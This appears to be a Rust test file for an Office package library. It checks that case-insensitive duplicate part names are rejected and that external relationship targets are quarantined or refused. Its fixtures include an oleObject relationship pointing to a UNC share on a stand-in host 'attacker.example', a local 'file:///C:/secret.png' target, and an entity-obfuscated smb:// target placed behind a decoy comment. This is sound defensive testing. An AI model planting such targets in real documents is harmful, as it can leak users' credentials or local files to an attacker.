//! Open-time security policy tests: ASCII case-insensitive duplicate part names and
//! external relationship quarantine / rejection.

use pptx5_opc::{
    audit_opc_package, ArchiveLimits, ExternalRelationshipPolicy, ExternalTargetKind, OpcError,
    OpcPackage, ZipSecurityPolicy, QUARANTINED_TARGET,
};

const CT: &str = "<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"/>";

fn package_with_root_rels(rels: &str) -> Vec<u8> {
    let mut pkg = OpcPackage::new_empty();
    pkg.set_part("[Content_Types].xml", CT.as_bytes().to_vec());
    pkg.set_part("_rels/.rels", rels.as_bytes().to_vec());
    pkg.set_part("ppt/slides/slide1.xml", b"<sld/>".to_vec());
    pkg.set_part(
        "ppt/slides/_rels/slide1.xml.rels",
        concat!(
            "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">",
            "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/image\" ",
            "Target=\"file:///C:/secret.png\" TargetMode=\"External\"/>",
            "<Relationship Id=\"rId2\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink\" ",
            "Target=\"https://example.com/\" TargetMode=\"External\"/>",
            "</Relationships>"
        )
        .as_bytes()
        .to_vec(),
    );
    pkg.to_bytes().expect("zip")
}

const ROOT_RELS_UNC: &str = concat!(
    "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">",
    "<Relationship Id=\"rId9\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject\" ",
    "Target=\"\\\\attacker.example\\share\\x.bin\" TargetMode=\"External\"/>",
    "</Relationships>"
);

#[test]
fn case_insensitive_duplicate_part_names_are_rejected() {
    let mut pkg = OpcPackage::new_empty();
    pkg.set_part("ppt/slides/slide1.xml", b"<a/>".to_vec());
    pkg.set_part("ppt/Slides/Slide1.XML", b"<b/>".to_vec());
    let bytes = pkg.to_bytes().expect("zip");
    match OpcPackage::from_bytes(&bytes, ArchiveLimits::default()) {
        Err(OpcError::MalformedZip(msg)) => assert!(msg.contains("case-insensitive"), "{msg}"),
        other => panic!("expected duplicate rejection, got {other:?}"),
    }
    let relaxed = ZipSecurityPolicy {
        reject_duplicates: false,
        ..ZipSecurityPolicy::default()
    };
    assert!(OpcPackage::from_bytes_with_policy(&bytes, relaxed).is_ok());
}

#[test]
fn default_open_quarantines_local_and_network_external_targets() {
    let bytes = package_with_root_rels(ROOT_RELS_UNC);
    let pkg = OpcPackage::from_bytes(&bytes, ArchiveLimits::default()).expect("open");
    let q = pkg.quarantined_external_relationships();
    assert_eq!(q.len(), 2, "{q:?}");
    let kinds: Vec<ExternalTargetKind> = q.iter().map(|r| r.kind).collect();
    assert!(kinds.contains(&ExternalTargetKind::NetworkShare));
    assert!(kinds.contains(&ExternalTargetKind::LocalFile));

    let slide_rels = pkg
        .get_part_str("ppt/slides/_rels/slide1.xml.rels")
        .expect("slide rels");
    assert!(slide_rels.contains(&format!("Target=\"{QUARANTINED_TARGET}\"")));
    assert!(!slide_rels.contains("secret.png"));
    assert!(slide_rels.contains("https://example.com/"));
    let root = pkg.get_part_str("_rels/.rels").expect("root rels");
    assert!(!root.contains("attacker"));

    // The neutralized package saves and reopens with nothing left to quarantine.
    let saved = pkg.to_bytes().expect("save");
    let reopened = OpcPackage::from_bytes(&saved, ArchiveLimits::default()).expect("reopen");
    assert!(reopened.quarantined_external_relationships().is_empty());
    let report = audit_opc_package(&reopened, ArchiveLimits::default());
    assert!(!report
        .findings
        .iter()
        .any(|f| f.code == "OPC_UNSAFE_EXTERNAL_REL"));
}

#[test]
fn reject_policy_fails_open_and_allow_policy_keeps_targets() {
    let bytes = package_with_root_rels(ROOT_RELS_UNC);
    let reject = ZipSecurityPolicy {
        external_relationships: ExternalRelationshipPolicy::Reject,
        ..ZipSecurityPolicy::default()
    };
    assert!(matches!(
        OpcPackage::from_bytes_with_policy(&bytes, reject),
        Err(OpcError::UnsafeExternalRelationship(_))
    ));

    let allow = ZipSecurityPolicy {
        external_relationships: ExternalRelationshipPolicy::Allow,
        ..ZipSecurityPolicy::default()
    };
    let pkg = OpcPackage::from_bytes_with_policy(&bytes, allow).expect("allow");
    assert!(pkg.quarantined_external_relationships().is_empty());
    assert!(pkg
        .get_part_str("_rels/.rels")
        .expect("rels")
        .contains("attacker.example"));
    // The audit still reports what the host chose to keep.
    let report = audit_opc_package(&pkg, ArchiveLimits::default());
    let unsafe_count = report
        .findings
        .iter()
        .filter(|f| f.code == "OPC_UNSAFE_EXTERNAL_REL")
        .count();
    assert_eq!(unsafe_count, 2);
}

#[test]
fn entity_obfuscated_and_malformed_rels_cannot_bypass_the_policy() {
    let obfuscated = concat!(
        "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">",
        "<!-- <Relationship Id=\"decoy\" Target=\"https://ok\" TargetMode=\"External\"/> -->",
        "<Relationship\tId='rId1'\nType='t'  Target = '&#x73;mb://host/share' TargetMode='External' />",
        "</Relationships>"
    );
    let pkg = OpcPackage::from_bytes(
        &package_with_root_rels(obfuscated),
        ArchiveLimits::default(),
    )
    .expect("open");
    assert!(pkg
        .quarantined_external_relationships()
        .iter()
        .any(|r| r.kind == ExternalTargetKind::NetworkShare && r.id == "rId1"));

    let malformed = "<Relationships><Relationship Id=\"r\" Target=\"smb://h/s";
    assert!(
        OpcPackage::from_bytes(&package_with_root_rels(malformed), ArchiveLimits::default())
            .is_err()
    );
}
